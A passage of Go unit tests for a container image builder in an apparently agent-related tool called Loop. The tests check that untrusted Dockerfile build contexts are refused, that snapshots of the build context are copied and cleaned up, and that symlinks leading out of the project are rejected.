	const image, dir, contextDir = "proj-agent:latest", "/proj", "/proj/.loop/container"
	labels := map[string]string{ParentIDLabel: "sha256:p"}
	tests := []struct {
		name        string
		dockerfile  string
		noTrust     bool
		distrust    bool
		trustErr    error
		snapshotErr error
		builds      bool
		wantErr     string
	}{
		{name: "the trusted context", dockerfile: "FROM loop-agent:latest\nRUN true\n", builds: true},
		{name: "a context the owner didn't trust", dockerfile: "FROM loop-agent:latest\nRUN true\n", distrust: true, wantErr: errUntrustedBuild.Error()},
		{name: "no trust store", dockerfile: "FROM loop-agent:latest\nRUN true\n", noTrust: true, wantErr: errUntrustedBuild.Error()},
		{name: "Loop's default Dockerfile needs no trust", dockerfile: defaultDockerfile("loop-agent:latest"), distrust: true, builds: true},
		{name: "Loop's default Dockerfile without a trust store", dockerfile: defaultDockerfile("loop-agent:latest"), noTrust: true, builds: true},
		{name: "reading the trust fails", dockerfile: "FROM loop-agent:latest\n", trustErr: errors.New("bad trust file"), wantErr: "bad trust file"},
		{name: "copying the context fails", snapshotErr: fs.ErrPermission, wantErr: "copying the build context /proj/.loop/container: permission denied"},
	}
	for _, tc := range tests {
		s.Run(tc.name, func() {
			s.SetupTest()
			s.files[dfPath(dir)] = []byte(tc.dockerfile)
			s.distrust, s.trustErr = tc.distrust, tc.trustErr
			if tc.builds {
				s.client.On("ImageBuildFileLabels", mock.Anything, "/snap", "Dockerfile", image, labels).Return(nil)
			}
			m := s.newMgr(nil, nil)
			if tc.noTrust {
				m.SetBuildTrust(nil)
			}
			cleaned := false
			m.snapshot = func(root, c string) (string, buildctx.Files, func(), error) {
				require.Equal(s.T(), dir, root)
				require.Equal(s.T(), contextDir, c)
				if tc.snapshotErr != nil {
					return "", nil, nil, tc.snapshotErr
				}
				return "/snap", s.contextFiles(c), func() { cleaned = true }, nil
			}
			err := m.build(context.Background(), image, dir, contextDir, []string{dir}, labels)
			if tc.wantErr != "" {
				require.EqualError(s.T(), err, tc.wantErr)
			} else {
				require.NoError(s.T(), err)
			}
			require.Equal(s.T(), tc.snapshotErr == nil, cleaned)
			if !tc.builds {
				s.client.AssertNotCalled(s.T(), "ImageBuildFileLabels", mock.Anything, mock.Anything, mock.Anything, mock.Anything, mock.Anything)
			}
			s.client.AssertExpectations(s.T())
		})
	}
}

func TestSnapshotContext(t *testing.T) {
	dir := t.TempDir()
	contextDir := filepath.Join(dir, ".loop", "container")
	require.NoError(t, os.MkdirAll(contextDir, 0o755))
	require.NoError(t, os.WriteFile(filepath.Join(contextDir, "Dockerfile"), []byte("FROM loop-agent:latest\n"), 0o644))

	dst, files, cleanup, err := snapshotContext(dir, contextDir)
	require.NoError(t, err)
	require.Equal(t, buildctx.Files{"Dockerfile": buildctx.FileDigest([]byte("FROM loop-agent:latest\n"), 0o644)}, files)
	got, err := os.ReadFile(filepath.Join(dst, "Dockerfile"))
	require.NoError(t, err)
	require.Equal(t, "FROM loop-agent:latest\n", string(got))
	cleanup()
	require.NoDirExists(t, dst)

	// A context dir that leads out of the project isn't copied.
	other := t.TempDir()
	require.NoError(t, os.Symlink(contextDir, filepath.Join(other, "container")))
	_, _, _, err = snapshotContext(other, filepath.Join(other, "container"))
	require.True(t, osutil.IsEscape(err))

	// Nor is a missing one.
	_, _, _, err = snapshotContext(dir, filepath.Join(dir, "missing"))
	require.ErrorIs(t, err, fs.ErrNotExist)
}

func TestSnapshotContextNoTempDir(t *testing.T) {
	dir := t.TempDir()
	t.Setenv("TMPDIR", filepath.Join(dir, "missing"))
	_, _, _, err := snapshotContext(dir, dir)
	require.ErrorIs(t, err, fs.ErrNotExist)
}
